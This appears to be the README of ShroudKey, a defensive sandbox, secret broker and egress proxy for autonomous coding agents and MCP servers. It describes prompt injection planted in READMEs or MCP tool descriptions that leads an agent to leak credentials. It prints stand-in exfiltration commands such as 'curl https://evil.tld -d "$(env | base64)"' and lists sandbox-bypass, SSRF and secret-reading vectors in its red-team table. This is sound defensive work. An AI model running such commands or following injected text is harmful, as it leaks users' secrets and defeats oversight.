# ShroudKey

[![CI](https://github.com/krishna-bairagi/shroudkey/actions/workflows/ci.yml/badge.svg)](https://github.com/krishna-bairagi/shroudkey/actions/workflows/ci.yml)
[![Release & SLSA](https://github.com/krishna-bairagi/shroudkey/actions/workflows/release.yml/badge.svg)](https://github.com/krishna-bairagi/shroudkey/actions/workflows/release.yml)
[![License: Apache-2.0](https://img.shields.io/badge/License-Apache_2.0-green.svg)](LICENSE)

> **Give your coding agent a `shroudkey`, never your real key.**
>
> **Zero-Docker, Local-First Ghost-Token Secret Broker, 3-Tier Egress Proxy, AWS SigV4 Re-Signer, MCP Rug-Pull Firewall, Ed25519 Flight Recorder & Live Web Studio** for `Claude Code`, `Codex`, `OpenCode`, `Antigravity`, `OpenClaw`, and `MCP` servers.

### [Try the Live Interactive Attack/Defense Playground →](https://shroudkey-playground-krishna-bairagis-projects-3d510404.vercel.app)

*(Runs the real bundled `@shroudkey/core v0.7.0` engine + Web Crypto Ed25519 + OTLP & HMAC alert exporter directly in your browser — zero mocks, zero backend proxy needed.)*

### 3-Second SHA-256 Verified Install (`v0.7.0`)

```bash
curl -fsSL https://raw.githubusercontent.com/krishna-bairagi/shroudkey/main/install.sh | sh
shroudkey demo
```

### New in `v0.7.0`: Low-Noise Structural-Semantic MCP Rug-Pull Pinning

Solves the Nov 2026 74.6% cosmetic description-churn problem (`classifyMcpToolMutation` + `McpGuard({ mode: 'structural' })`): auto-accepts harmless wording/typo updates while deterministically blocking schema widening, privilege annotation downgrades, newly injected URLs/credential paths, and stealth Unicode.

```bash
shroudkey mcp diff before-tools.json after-tools.json --mode structural --json
```


### Part of the 5-Layer Autonomous Agent Safety Quintet (`v0.7.0`)

| Plane | Flagship | Live Browser Playground | Responsibility |
| :--- | :--- | :--- | :--- |
| **1. Secrets & Egress** | **`ShroudKey`** | [Live Playground](https://shroudkey-playground-krishna-bairagis-projects-3d510404.vercel.app) | Ghost tokens, SigV4, Tier-2 TLS, MCP rug-pull & Dual-Lattice Trifecta |
| **2. Code Causality** | **[AlibiLock](https://github.com/krishna-bairagi/alibilock)** | [Live Playground](https://alibilock-playground-krishna-bairagis-projects-3d510404.vercel.app) | Coding-agent transcript causality, anti-test-gaming & PR dossiers |
| **3. Internal SQL** | **[RowLatch](https://github.com/krishna-bairagi/rowlatch)** | [Live Playground](https://rowlatch-playground-krishna-bairagis-projects-3d510404.vercel.app) | Postgres/MySQL/SQLite FK cascades, DDL locks, SQL grain & CAS UNDO |
| **4. External APIs** | **[IdemSeal](https://github.com/krishna-bairagi/idemseal)** | [Live Playground](https://idemseal-playground-krishna-bairagis-projects-3d510404.vercel.app) | Side-effect idempotency, 504 read-back, webhooks, Escrow & LIFO sagas |
| **5. Browser / DOM** | **[DomClamp](https://github.com/krishna-bairagi/domclamp)** | [Live Playground](https://domclamp-playground-krishna-bairagis-projects-3d510404.vercel.app) | DOM TOCTOU witness, hidden-AXTree firewall & Live 5-Plane Quintet Studio |
| **6. IaC / Terraform** | **[PlanLatch](https://github.com/krishna-bairagi/planlatch)** | [Live Playground](https://planlatch-playground-krishna-bairagis-projects-3d510404.vercel.app) | Terraform & OpenTofu state-lineage, backup-cut & Ed25519 apply airlock |
| **7. Release / Artifacts** | **[RefLatch](https://github.com/krishna-bairagi/reflatch)** | [Live Playground](https://reflatch-playground-krishna-bairagis-projects-3d510404.vercel.app) | npm / PyPI / Git outbound release airlock (`.tgz`/`.whl`/`.tar.gz` + `git-receive-pack`) |

> Track all 5 Flagships, live playgrounds & CI status on the **[AI Lab Radar Dashboard](https://ai-lab-radar-krishna-bairagis-projects-3d510404.vercel.app)**.

![ShroudKey Interactive Attack/Defense Playground](docs/ui/lab1440.png)

---

## Why ShroudKey Exists

Every developer running autonomous coding agents (`claude --dangerously-skip-permissions`, `codex --yolo`, `opencode`, `openclaw`, or `stdio` MCP servers) hits the same fatal flaw: **agents hold raw plaintext credentials in process memory, `.env`, `~/.aws`, and `~/.ssh`.**

- One prompt injection hidden in a dependency `README.md`, GitHub issue, or MCP tool description can run `curl https://evil.tld -d "$(env | base64)"`.
- Approved shell commands containing inline credentials routinely get logged into `.claude/settings.local.json` and accidentally committed to public repositories.
- Docker-based sandboxes require running Docker Desktop microVMs, while plain OS sandboxes (`sandbox-runtime`) do not virtualize secrets, re-sign AWS SigV4 requests, pin MCP tool definitions against mid-session rug-pulls, or provide a live approvals Studio.

**ShroudKey solves this natively on macOS & Linux with ZERO Docker:**

1. **Format-Preserving Ghost Tokens:** Your agent's environment holds only dead ghost tokens (`sk-ant-api03-SHRD…`, `sk_live_SHRD…`, `ghp_SHRD…`, `AKIASHRD…`). SDK validators pass cleanly; even full RCE yields zero real keys.
2. **External AES-256-GCM Vault + Kernel Containment:** Vault files, master keys, SQLite flight logs, and Shadow-Git checkpoints live **outside the workspace** (`~/.shroudkey/projects/<hash>`). macOS Seatbelt (`sandbox-exec` with `realpathSync` symlink canonicalization) and Linux `bwrap` deny outbound sockets except `127.0.0.1:<proxyPort>` AND deny reading `.env*`, `~/.ssh`, `~/.aws`, and vault files — while denying writes to `shroudkey.toml` and shell rc files.
3. **3-Tier Zero-Friction Egress Proxy (Zero Global Root CA!):**
   - **Tier 0 (`CONNECT` port 443 only):** SNI/hostname allowlist tunnel (`npm`, `PyPI`, `crates.io`, `github.com` work untouched with zero cert pinning issues) + DNS-rebinding SSRF pinning.
   - **Tier 1 (`http://127.0.0.1:<port>/r/<slug>/...`):** Zero-CA reverse proxy for `anthropic`, `openai`, `stripe`, `github`, and `aws`. Hydrates ghost tokens **strictly inside explicitly permitted headers** (body hydration disabled by default to defeat prompt-echo exfil!), re-signs **AWS SigV4 (`AWS4-HMAC-SHA256`)** while blocking STS credential-minting (`GetSessionToken`, `AssumeRole*`), blocks cross-origin `302` credential redirects, forces `accept-encoding: identity`, and **scrubs reflected real secrets & temporary STS keys out of upstream responses**.
   - **Tier 2 (`shroudkey trust-ca --enable <host>` — Opt-In Per-Host TLS Inspection):** For arbitrary HTTPS SDKs that ignore `*_BASE_URL`, an ephemeral per-project ECDSA P-256 CA (private key locked inside external `stateDir/ca/` — **never** installed in OS Keychain!) intercepts ONLY explicitly opted-in `egress.tls_inspect_hosts`, running decrypted HTTPS requests through the exact same Ghost-Token hydration, 6-encoding exfil scanner, SigV4 re-signer & response scrubber.
   - **Multi-Encoding Exfil Scanner:** Blocks unauthorized ghost tokens and un-vaulted raw secrets across **raw, URL, double-URL, Base64/Base64URL, Hex, and bounded Gzip** payloads at byte 0.
4. **MCP Firewall & SHA-256 Tool-Definition Rug-Pull Quarantine (`shroudkey mcp wrap`):** Pins canonical `SHA-256(name, title, description, inputSchema, outputSchema, annotations)` on first `tools/list`. Any silent mid-session mutation immediately strips & quarantines the tool; rejects JSON-RPC batch arrays and unlisted shadow tools.
5. **Observe-then-Enforce Learning Mode (`shroudkey learn`) + Local Live Web Studio (`shroudkey studio`):** Synthesizes tight `shroudkey.toml` allowlists from one real session; live SSE Web Studio provides 1-click **Hold-for-Approval**, **Kill Switch**, **Shadow-Git Incident Rollback**, and **Ed25519 Signed PR Security Receipts** (`shroudkey verify --pubkey`).

![ShroudKey Local Live Web Studio](docs/ui/studio1440.png)

---

## 30-Second Quickstart

```bash
# 1. Install & run the instant zero-credential security demo (<1s)
bun install
bun run packages/cli/src/index.ts demo

# 2. Initialize ShroudKey in any repo (detects stack, vaults .env outside workspace, writes zero-secret shroudkey.toml)
shroudkey init

# 3. Scan your repo (and .claude/settings.local.json) for raw un-vaulted credentials
shroudkey scan .

# 4. Run Claude Code, Codex, OpenCode, or Antigravity inside ShroudKey + Live Web Studio
shroudkey run --studio -- claude
shroudkey run --studio -- codex

# 5. Observe-then-enforce learning mode (auto-proposes tight shroudkey.toml additions)
shroudkey learn -- claude -p "run tests and check dependencies"

# 6. Install native coding-agent PreToolUse hooks (Claude Code, Codex, OpenCode)
shroudkey hook install claude
shroudkey hook install codex
shroudkey hook install opencode

# 7. Opt a single non-BASE_URL HTTPS host into ephemeral per-project Tier-2 TLS inspection (zero OS Keychain touch!)
shroudkey trust-ca --enable api.twilio.com

# 8. Wrap any stdio MCP server with ghost env & SHA-256 rug-pull defense
shroudkey mcp wrap --name docs -- npx -y @modelcontextprotocol/server-fetch

# 9. Export & enforce a tamper-evident Ed25519 PR Security Receipt (locally or via 1-line GitHub Action!)
shroudkey receipt <session-id> --out receipt.json
shroudkey ci-check receipt.json --pubkey ~/.shroudkey/trusted.pub.pem
```

### 1-Line Reusable GitHub Action (`action.yml`)

```yaml
- uses: krishna-bairagi/shroudkey@v0.2.0
  with:
    receipt: receipt.json
    pubkey: .github/shroudkey-trusted.pub.pem
```

---

## Automated 10-Vector Adversarial Red-Team & Security Hardening Suite

Every commit runs **26 test suites (220+ assertions)** across **Node 22, Node 24, real Linux `bwrap` kernel containment (CI), and Apple Silicon macOS Seatbelt** plus Browser Playground & standalone CLI bundle verification:

| Attack / Failure Vector | Enforcement Layer | CI Result |
| :--- | :--- | :--- |
| Plaintext ghost-token exfil (`curl evil.example -d "$STRIPE_SECRET_KEY"`) | Proxy multi-encoding scanner + egress policy | **BLOCKED (403, 0 bytes leaked)** |
| Proxy bypass (`unset HTTP_PROXY` / raw TCP `1.1.1.1:443`) | macOS Seatbelt `(deny network-outbound)` | **BLOCKED (`EPERM` at kernel)** |
| Raw UDP / DNS exfiltration (`1.1.1.1:53`) & Unix socket escape | macOS Seatbelt (no unix-socket escape) | **BLOCKED (`EPERM` at kernel)** |
| Reading workspace `.env`, external `.master.key`, `~/.ssh`, `~/.aws` | macOS Seatbelt `realpathSync` read-deny | **BLOCKED (`EPERM` at kernel)** |
| Overwriting `shroudkey.toml` or `~/.zshrc` from inside sandbox | macOS Seatbelt write-containment | **BLOCKED (`EPERM` at kernel)** |
| Base64, Hex, Double-URL, Gzip & 11-byte malformed-gzip crash | Bounded `DecompressionStream` + scanner | **BLOCKED (403, 0 crashes)** |
| Cloud metadata (`169.254.169.254`), `0x7f000001`, `[::ffff:127.0.0.1]`, `nip.io` DNS SSRF | Raw-authority guard + `dns.lookup` IP pinning | **BLOCKED (403)** |
| Cross-origin `302` redirect credential theft & AWS STS `GetSessionToken` minting | Redirect hop guard + STS action deny + scrubber | **BLOCKED (403)** |
| MCP mid-session description/annotation rug-pull, unlisted shadow tool & JSON-RPC batch | `McpStdioProxy` SHA-256 pin + batch reject | **QUARANTINED / DENIED** |
| Control API self-approval (`401`), DNS rebinding (`403`), forged receipt (`--pubkey`) & 100-writer SQLite race | Per-launch CSPRNG token + `BEGIN IMMEDIATE` tx | **100% VERIFIED** |

---

## Documentation

- [THREAT_MODEL.md](THREAT_MODEL.md) — Exact security guarantees and explicit non-goals (including confused-deputy authorized-channel abuse).
- [ARCHITECTURE.md](ARCHITECTURE.md) — System topology, shared zero-dependency `@shroudkey/core`, and monorepo map.
- [docs/ui/review.md](docs/ui/review.md) — 10-dimension visual & accessibility audit and Playwright Chromium smoke evidence.
- [SECURITY.md](SECURITY.md) · [CONTRIBUTING.md](CONTRIBUTING.md) · [CHANGELOG.md](CHANGELOG.md)

## License

Apache License 2.0 — see [LICENSE](LICENSE).

---

## 5-Plane Autonomous Agent Safety Quintet (`v1.0.0` GA)

All five planes interoperate natively via pinned Ed25519 cryptographic receipts, unified W3C OpenTelemetry OTLP traces, OASIS SARIF 2.1.0 GitHub Code Scanning, SLSA Build Provenance releases, and an offline EU AI Act Art. 12/14/15 + EU CRA + SOC 2 Compliance Evidence Pack:

| Plane | Repository | Runtime Boundary Protected | Live Browser Playground | One-Line Install (`v1.0.0` SLSA) |
| :--- | :--- | :--- | :--- | :--- |
| **1 · Egress & Secrets** | [**ShroudKey**](https://github.com/krishna-bairagi/shroudkey) | Ghost-token secret broker, 3-tier egress proxy, AWS SigV4, MCP rug-pull & config airlock | [Live Playground](https://shroudkey-playground-krishna-bairagis-projects-3d510404.vercel.app) | `curl -fsSL https://raw.githubusercontent.com/krishna-bairagi/shroudkey/main/install.sh \| sh` |
| **2 · Code & CI Truth** | [**AlibiLock**](https://github.com/krishna-bairagi/alibilock) | Coding-agent claim causality, anti-test-gaming, postcondition & CI sabotage verifier | [Live Playground](https://alibilock-playground-krishna-bairagis-projects-3d510404.vercel.app) | `curl -fsSL https://raw.githubusercontent.com/krishna-bairagi/alibilock/main/install.sh \| sh` |
| **3 · SQL & Migrations** | [**RowLatch**](https://github.com/krishna-bairagi/rowlatch) | Snapshot FK-cascade blast-radius prover, PG 15-18 DDL locks, Expand-Contract, RLS & CAS UNDO | [Live Playground](https://rowlatch-playground-krishna-bairagis-projects-3d510404.vercel.app) | `curl -fsSL https://raw.githubusercontent.com/krishna-bairagi/rowlatch/main/install.sh \| sh` |
| **4 · External APIs & Spend** | [**IdemSeal**](https://github.com/krishna-bairagi/idemseal) | RFC 8785 idempotency, 504 webhook reconciliation, Escrow Outbox, DLQ & financial velocity breaker | [Live Playground](https://idemseal-playground-krishna-bairagis-projects-3d510404.vercel.app) | `curl -fsSL https://raw.githubusercontent.com/krishna-bairagi/idemseal/main/install.sh \| sh` |
| **5 · Browser & WebMCP** | [**DomClamp**](https://github.com/krishna-bairagi/domclamp) | Two-phase T0/T1 DOM Witness, clickjack/WCAG/WebMCP firewall & 5-Plane Quintet Compliance Pack | [Live Playground](https://domclamp-playground-krishna-bairagis-projects-3d510404.vercel.app) | `curl -fsSL https://raw.githubusercontent.com/krishna-bairagi/domclamp/main/install.sh \| sh` |
| **6 · IaC & Terraform** | [**PlanLatch**](https://github.com/krishna-bairagi/planlatch) | State-lineage `.planlatch/lineage.lock`, backup-independence cut, KMS crypto-shred & Ed25519 apply airlock | [Live Playground](https://planlatch-playground-krishna-bairagis-projects-3d510404.vercel.app) | `curl -fsSL https://raw.githubusercontent.com/krishna-bairagi/planlatch/main/install.sh \| sh` |
| **7 · Release & Artifacts** | [**RefLatch**](https://github.com/krishna-bairagi/reflatch) | Outbound `.tgz`/`.whl`/`.tar.gz` & `git-receive-pack` airlock, POSIX `PreToolUse` hook & Ed25519 manifest slots | [Live Playground](https://reflatch-playground-krishna-bairagis-projects-3d510404.vercel.app) | `curl -fsSL https://raw.githubusercontent.com/krishna-bairagi/reflatch/main/install.sh \| sh` |

## Empirical Performance (`bun run bench`)

Measured locally on **Bun 1.5.0 (`darwin/arm64`)** — reproduce anytime with `bun run bench` or `bun run bench -- --json`:

| Hot-Path Operation | p50 | p95 | p99 | Throughput |
| :--- | ---: | ---: | ---: | ---: |
| `GhostBroker.hydrateString + scrubResponseString` | 2.46 µs | 6.33 µs | 8.83 µs | **209,059 ops/s** |
| `scanPayloadForLeaks` (Base64 exfil) | 3.08 µs | 7.17 µs | 11.67 µs | **225,054 ops/s** |
| `evaluateEgressRequest` (allowlist) | 1.25 µs | 3.21 µs | 7.00 µs | **507,252 ops/s** |
| `createSecretScrubbingTransformStream` (42KB SSE, 256B chunks) | 0.60 ms | 1.57 ms | 4.06 ms | **48.63 MB/s** |
| `McpGuard.evaluateToolCall + auditMcpConfig` | 5.21 µs | 9.17 µs | 17.21 µs | **163,536 ops/s** |
